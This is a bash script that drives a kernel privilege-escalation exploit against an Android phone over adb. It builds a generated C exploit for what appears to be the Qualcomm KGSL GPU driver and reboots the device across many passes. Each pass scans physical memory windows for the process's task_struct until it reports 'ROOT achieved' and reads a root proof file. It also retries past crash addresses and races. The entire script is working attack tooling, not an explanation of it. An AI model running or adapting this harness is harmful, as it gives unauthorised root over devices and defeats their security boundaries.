#!/usr/bin/env bash
# Overnight runner: repeatedly scans ONLY physical windows already known to be
# safe, with the fixed TLB flush and the comm-based task locator. Each pass
# reboots the phone, so kernel slabs are laid out differently and our
# task_struct has fresh chances to appear inside a scanned window.
#
# Log: /tmp/kgsl_night.log ; proof: /data/local/tmp/root_proof
# If the phone ever hangs, the script logs it and stops (host cannot reset it).
set -u
cd "$(dirname "$0")/.." || exit 1
NDK_BIN=/home/dev/cdda-bb/tc/android-ndk-r19c/toolchains/llvm/prebuilt/linux-x86_64/bin
CC="$NDK_BIN/armv7a-linux-androideabi27-clang"
SRC_IN=tools/kgsl-a64-kread3.c
SRC_OUT=tools/kgsl-a64-night.c
BIN=/tmp/kgsl-a64-night
CON=/tmp/nightscan.console
LOG=/tmp/kgsl_night.log
PASSES=${PASSES:-20}

say() { printf '%s %s\n' "$(date '+%H:%M:%S')" "$*" | tee -a "$LOG"; }

[ -f "$SRC_IN" ] || { say "[-] missing $SRC_IN"; exit 1; }
say "[*] generating + building night scan"
python3 -I tools/gen_rootscan.py "$SRC_IN" "$SRC_OUT" >>"$LOG" 2>&1 || { say "[-] generation failed"; exit 1; }
"$CC" -static -O2 -w -o "$BIN" "$SRC_OUT" >>"$LOG" 2>&1 || { say "[-] build failed"; exit 1; }

device_ready() {
    timeout 220 adb wait-for-device >/dev/null 2>&1 || return 1
    timeout 90 adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 45 ]; do sleep 2; i=$((i+1)); done; getprop sys.boot_completed' 2>/dev/null | grep -q 1
}

# start:end pairs, ordered by promise. All were scanned safely before.
RANGES="90000000:afe00000 d0000000:eac00000 f0000000:ffe00000 86800000:86c00000 \
40000000:48800000 48800000:4cc00000 4d000000:50000000 50000000:5fe00000 \
60000000:6fe00000 70000000:7fe00000 b0000000:cfe00000"

for PASS in $(seq 1 "$PASSES"); do
    say "[*] ===== pass $PASS/$PASSES ====="
    for R in $RANGES; do
        S=${R%%:*}; E=${R##*:}
        for TRY in 1 2 3; do
            if ! device_ready; then say "[-] device not ready (hang); stopping night run"; exit 2; fi
            say "[*] pass $PASS range 0x$S-0x$E try $TRY"
            adb reboot >/dev/null 2>&1 || true
            if ! device_ready; then say "[-] no boot after reboot; stopping"; exit 2; fi
            adb push "$BIN" /data/local/tmp/ >/dev/null 2>&1 || { sleep 3; continue; }

            : > "$CON"
            timeout 420 adb shell "chmod 755 /data/local/tmp/kgsl-a64-night; env ALIAS=1 START=0x$S END=0x$E /data/local/tmp/kgsl-a64-night" >"$CON" 2>&1

            { echo "=== pass $PASS range 0x$S-0x$E try $TRY $(date)"; cat "$CON"; } >>"$LOG"

            if grep -q "ROOT achieved\|got uid 0" "$CON"; then
                say "[+] ROOT in range 0x$S-0x$E (pass $PASS)"
                adb shell 'cat /data/local/tmp/root_proof' 2>/dev/null | sed 's/^/[proof] /' | tee -a "$LOG"
                exit 0
            fi
            if grep -q "task not found in range" "$CON"; then
                say "[i] range 0x$S-0x$E clean, no task"
                break
            fi
            LAST=$(grep '^\[8w\]' "$CON" 2>/dev/null | tail -1 | awk '{print $2}')
            if [ -n "$LAST" ]; then
                say "[i] died at 0x$LAST in 0x$S-0x$E"
                S=$(printf '%x' $((0x$LAST + 0x200000)))
                if [ $((0x$S)) -ge $((0x$E)) ]; then break; fi
                continue
            fi
            say "[i] early race death, retrying range"
        done
    done
done

say "[*] night run finished all passes (no ROOT). See /tmp/kgsl_night.log."
exit 0
